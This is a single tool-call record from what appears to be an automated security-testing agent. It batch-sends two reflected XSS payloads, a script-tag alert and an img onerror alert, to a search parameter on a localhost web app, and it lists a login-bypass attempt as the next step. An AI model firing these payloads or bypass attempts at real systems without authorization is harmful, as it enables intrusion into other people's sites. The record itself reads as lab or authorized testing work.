# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试/search.php GET参数q的XSS反射

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应体是否包含未转义payload原文","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","concurrent":3,"keyword":"alert","method":"GET","paths":"/search.php?q=\u003cscript\u003ealert(document.domain)\u003c/script\u003e\n/search.php?q=\"\u003e\u003cimg src=x onerror=alert(1)\u003e","regexp-match":"(\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|\u003cimg src=x onerror=alert\\(1\\)\u003e)","timeout":10},"human_readable_thought":"批量测试/search.php GET参数q的XSS反射","identifier":"search_xss_test","next_movements":[{"id":"attempt_login_bypass","op":"doing"}]}
```

